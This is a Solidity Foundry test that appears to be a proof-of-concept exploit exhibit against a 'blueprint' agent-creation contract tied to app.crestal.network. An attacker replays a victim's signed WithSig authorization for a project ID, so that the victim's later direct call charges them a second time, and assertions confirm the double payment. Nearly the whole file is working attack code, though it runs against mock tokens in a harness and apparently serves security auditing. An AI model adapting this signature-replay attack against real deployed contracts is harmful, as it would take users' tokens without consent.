// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_366_L11_r1 is ExhibitHarness {
    address victim;
    address attacker;
    bytes32 constant P1 = bytes32(uint256(1));
    string constant PROPOSAL = "proposal";
    string constant URL = "app.crestal.network";
    uint256 constant COST = 100e18;

    function _setup() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), COST);
        victim = vm.addr(0xA11CE);
        attacker = address(0xBEEF);
        mockToken.mint(victim, 1000e18);
        vm.prank(victim);
        mockToken.approve(address(blueprint), 1000e18);
    }

    function _sign() private view returns (bytes memory) {
        bytes32 digest = blueprint.getRequestDeploymentDigest(P1, PROPOSAL, URL);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(0xA11CE, digest);
        return abi.encodePacked(r, s, v);
    }

    function exploit() internal override {
        _setup();
        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);

        bytes memory sig = _sign();

        // Attacker replays victim's WithSig authorization for P1
        vm.prank(attacker);
        blueprint.createAgentWithTokenWithSig(P1, PROPOSAL, address(0), URL, address(mockToken), sig);

        // Victim later submits direct path for the same projectId
        vm.prank(victim);
        (bool ok,) = address(blueprint).call(
            abi.encodeWithSignature(
                "createAgentWithToken(bytes32,string,address,string,address)",
                P1, PROPOSAL, address(0), URL, address(mockToken)
            )
        );
        assertTrue(ok, "second call should succeed for double charge");
        assertEq(mockToken.balanceOf(victim), 800e18, "victim should be charged twice");
    }
}
